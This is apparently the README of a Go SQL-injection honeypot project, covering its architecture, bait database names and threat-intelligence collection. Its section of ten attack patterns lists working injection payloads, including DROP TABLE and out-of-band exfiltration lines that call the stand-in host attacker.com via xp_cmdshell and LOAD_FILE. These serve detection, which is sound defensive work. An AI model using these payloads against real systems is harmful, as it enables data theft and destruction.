# 🍯 DASM Honeypot - The Endless SQL Injection Trap

> *"Watching a script kiddie attack your honeypot is better than Netflix."* - Jose Luis Flores

## 💡 Inspiration

**Inspired by the Post from: [Jose Luis Flores](https://www.linkedin.com/posts/joseluisfloresflores_watching-a-script-kiddie-attack-your-honeypot-activity-7431329490976460801-9PfZ?utm_source=share&utm_medium=member_desktop&rcm=ACoAAA94WcwBIoRdkhsyHAtAYWz6dGV6CIJWnoE)** - He's really good!

This project was born from Jose's brilliant LinkedIn post about watching script kiddies attack honeypots. His description of SOC analysts watching attackers celebrate breaking into an empty room perfectly captures the spirit of defensive security. Check out his content - he shares incredible cybersecurity insights!

## 🎪 Show Me Your Honeypot!

**We want to see YOUR honeypot!** 🚀

This project is all about creativity, learning, and having fun with cybersecurity. Whether you've built:
- **SQL Injection** honeypots (like our starter!)
- **SSH/Telnet** honeypots
- **Web Application** honeypots
- **IDAM/Authentication** honeypots
- **API** honeypots
- **Database** honeypots (MySQL, PostgreSQL, MongoDB, etc.)
- **FTP/SMTP** honeypots
- **Docker/Container** honeypots
- **IoT Device** honeypots
- **Custom deception systems**
- **Something completely unique!**

**We want to showcase it!**

### How to Share Your Honeypot

1. **Fork this repo** and build your own version
2. **Add your honeypot** to [HONEYPOTS.md](HONEYPOTS.md) following the simple template
3. **Submit a Pull Request** - we'll review and merge it!
4. **Get featured** in our community showcase

Check out [HONEYPOTS.md](HONEYPOTS.md) to see other community honeypots and add yours!

**Let's build the ultimate collection of honeypots together!** 🎭✨

## 🎯 Project Vision

This project **started with a self-perpetuating, self-mutating SQL injection honeypot** that creates an endless hole for attackers to fall into. Think of it as a digital tar pit that wastes attacker time, resources, and gives them a false sense of victory while we collect free threat intelligence.

**But this is just the beginning!** We're building a community showcase of all types of honeypots - SQL injection, SSH, web applications, IDAM/authentication, APIs, databases, and more. The goal is to create an endless collection of rabbit holes for attackers to fall into, each more creative than the last!

### The Concept (Inspired by Real SOC Stories)

Picture this: Two cybersecurity analysts in a SOC watching a script kiddie attempt SQL injection attacks on what they think is a vulnerable database. The attacker is running classic UNION-based probing with automated tools, thinking they're making progress. Meanwhile, the honeypot is serving them an empty directory with `no_databases_here` - but they don't know that yet.

**The beauty:** We collect their IPs, payloads, tactics, and laugh the entire time because nothing beats watching someone celebrate breaking into an empty room. 🎭

## 🏗️ Architecture & Topology

```
┌─────────────────┐
│  Edge Router    │  (NAT inbound traffic)
│  (Public IP)    │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  HAProxy (HAP)  │  (Routes to honeypot)
│  Load Balancer  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  Isolated Host  │  (Network isolation)
│  (Docker Host)  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  Honeypot       │  (Our endless trap)
│  Container      │
└─────────────────┘
```

**Network Flow:**
1. Attackers hit the Edge Router (public-facing)
2. Traffic is NAT'd and forwarded to HAProxy
3. HAProxy routes SQL injection attempts to our isolated container
4. The honeypot container responds with tantalizing fake data
5. Attackers think they're making progress, but they're in an infinite loop
6. We log everything and collect threat intelligence

## 🎣 Top 10 SQL Injection Attack Patterns

Our honeypot will detect and respond to these common SQL injection techniques:

### 1. **UNION-Based Injection**
```sql
' UNION SELECT id,username,password FROM users WHERE id=1--
' UNION SELECT id,username,password FROM users WHERE id=1 AND 1=1--
' UNION SELECT id,username,password FROM users WHERE id=1 AND 1=2--
```

### 2. **Boolean-Based Blind Injection**
```sql
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'/*
' OR '1'='1'#
admin'--
admin'/*
admin'#
```

### 3. **Time-Based Blind Injection**
```sql
'; WAITFOR DELAY '00:00:05'--
'; SELECT SLEEP(5)--
'; pg_sleep(5)--
```

### 4. **Error-Based Injection**
```sql
' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
' AND extractvalue(rand(),concat(0x3a,version()))--
```

### 5. **Stacked Queries**
```sql
'; DROP TABLE users;--
'; INSERT INTO users VALUES ('hacker','password');--
```

### 6. **Out-of-Band Injection**
```sql
'; EXEC xp_cmdshell('nslookup attacker.com');--
'; SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.attacker.com\\a.txt'));--
```

### 7. **Second-Order Injection**
```sql
admin'; UPDATE users SET password='hacked' WHERE username='admin';--
```

### 8. **NoSQL Injection**
```javascript
{"$where": "this.username == 'admin' && this.password == 'admin' || '1'=='1'"}
```

### 9. **Comment-Based Bypass**
```sql
'/**/OR/**/1=1--
'/**/UNION/**/SELECT/**/NULL--
```

### 10. **Encoding-Based Bypass**
```sql
%27%20OR%20%271%27%3D%271
CHAR(39)+CHAR(32)+CHAR(79)+CHAR(82)+CHAR(32)+CHAR(39)+CHAR(49)+CHAR(39)+CHAR(61)+CHAR(39)+CHAR(49)
```

## 🎪 Enticing Database Names (The Bait)

We'll use alluring but not-too-obvious database names to entice attackers:

### Production-Like Names
- `prod_customer_data`
- `internal_billing_v2`
- `legacy_user_db`
- `staging_payment_gateway`
- `archive_employee_records`

### Alluring but Subtle
- `corp_financial_2024`
- `partner_integration_db`
- `compliance_audit_logs`
- `api_credentials_store`
- `backup_user_profiles`

### The "Hidden" Gems
- `_temp_admin_access`
- `dev_secret_keys`
- `migration_old_passwords`
- `test_production_copy`
- `old_customer_pii`

These names suggest value without being screaming red flags, making the honeypot more believable.

## 🚀 Technical Stack

### Go 1.26 Features We're Using

- **Green Tea Garbage Collector** (default) - Perfect for high-throughput honeypot operations
- **~30% Reduced cgo Overhead** - Better performance for network I/O
- **Stack-Based Slice Allocation** - Optimized memory usage for handling many concurrent attacks
- **Enhanced Error Handling** - Better logging and attack pattern detection

### Core Components

1. **HTTP Server** - Mimics vulnerable web application endpoints
2. **SQL Parser** - Detects and categorizes injection attempts
3. **Response Generator** - Creates believable fake database responses
4. **Mutation Engine** - Self-mutating schema and responses to prevent pattern recognition
5. **Logging System** - Comprehensive attack logging and threat intelligence collection
6. **Rate Limiting** - Prevents resource exhaustion while maintaining the illusion

## 🎨 Self-Mutating "Endless Hole" Features

### The Illusion of Progress

- **Progressive Disclosure**: Start with small hints, gradually reveal more "data"
- **Infinite Tables**: Generate fake table structures that seem to go on forever
- **Mutating Schemas**: Change database names, table structures, and column names periodically
- **Delayed Responses**: Simulate slow database queries to keep attackers engaged
- **Partial Success**: Make attackers think they're close to success, encouraging more attempts

### Attack Pattern Adaptation

- Learn from incoming attacks and adapt responses
- Mirror attacker's techniques back at them (meta-trolling)
- Create believable error messages that suggest they're on the right track
- Generate fake credentials that look real but lead nowhere

## 📋 Build Plan

### Phase 1: Foundation
- [ ] Set up Go 1.26 project structure
- [ ] Create Dockerfile for containerization
- [ ] Implement basic HTTP server with SQL injection detection
- [ ] Create logging infrastructure

### Phase 2: Core Honeypot Logic
- [ ] Implement SQL injection pattern detection (top 10 patterns)
- [ ] Build response generator for fake database results
- [ ] Create database name pool (enticing names)
- [ ] Implement basic mutation engine

### Phase 3: Advanced Features
- [ ] Self-mutating schema system
- [ ] Progressive disclosure mechanism
- [ ] Attack pattern learning and adaptation
- [ ] Rate limiting and resource management

### Phase 4: Deployment
- [ ] HAProxy configuration templates
- [ ] Docker Compose setup
- [ ] Network isolation configuration
- [ ] Monitoring and alerting integration

### Phase 5: Polish
- [ ] Enhanced logging and analytics
- [ ] Threat intelligence export formats
- [ ] Performance optimization
- [ ] Documentation and runbooks

## 🐳 Container Deployment

```bash
# Build the container
docker build -t dasm-honeypot:latest .

# Run in isolated network
docker run -d \
  --name dasm-honeypot \
  --network isolated \
  --restart unless-stopped \
  -p 8080:8080 \
  -v ./logs:/app/logs \
  dasm-honeypot:latest
```

## 📊 What We Collect

- **Attacker IPs** - Source addresses and geolocation
- **Payloads** - Exact SQL injection attempts
- **Tactics** - Attack patterns and techniques used
- **Timing** - Attack frequency and persistence
- **Tools** - Detection of automated tools (sqlmap, etc.)
- **Behavior** - How attackers react to our responses

## 🎭 The Fun Part

This honeypot is designed to:
- ✅ Waste attacker time and resources
- ✅ Provide free threat intelligence
- ✅ Give attackers a false sense of victory
- ✅ Create an endless loop they think they're escaping
- ✅ Make security analysts laugh (responsibly, of course)

## ⚠️ Legal & Ethical Considerations

**IMPORTANT:** This tool is for:
- ✅ Authorized security research
- ✅ Defensive security operations
- ✅ Threat intelligence gathering
- ✅ Educational purposes in controlled environments

**NOT for:**
- ❌ Active counter-attacks
- ❌ Unauthorized monitoring
- ❌ Retaliation against attackers
- ❌ Production systems without proper authorization

Always consult with your legal and security teams before deployment.

## 🤝 Contributing

This is a fun project! Contributions welcome, especially:
- New SQL injection patterns
- Creative database names
- Better mutation strategies
- Performance improvements
- Documentation enhancements

## 📝 License

[To be determined - likely MIT or similar permissive license]

## 🎬 Getting Started

```bash
# Clone the repository
git clone <repo-url>
cd dasm-honeypot

# Build and run
docker-compose up -d

# Watch the logs
docker-compose logs -f
```

## 🎯 Success Metrics

- Number of unique attacker IPs trapped
- Average time attackers spend in the honeypot
- Variety of attack patterns detected
- Amount of threat intelligence collected
- Laughs from the security team 😄

---

**Remember:** Nothing beats watching someone celebrate breaking into an empty room. 🎭

*Built with Go 1.26 and a healthy dose of cybersecurity humor.*
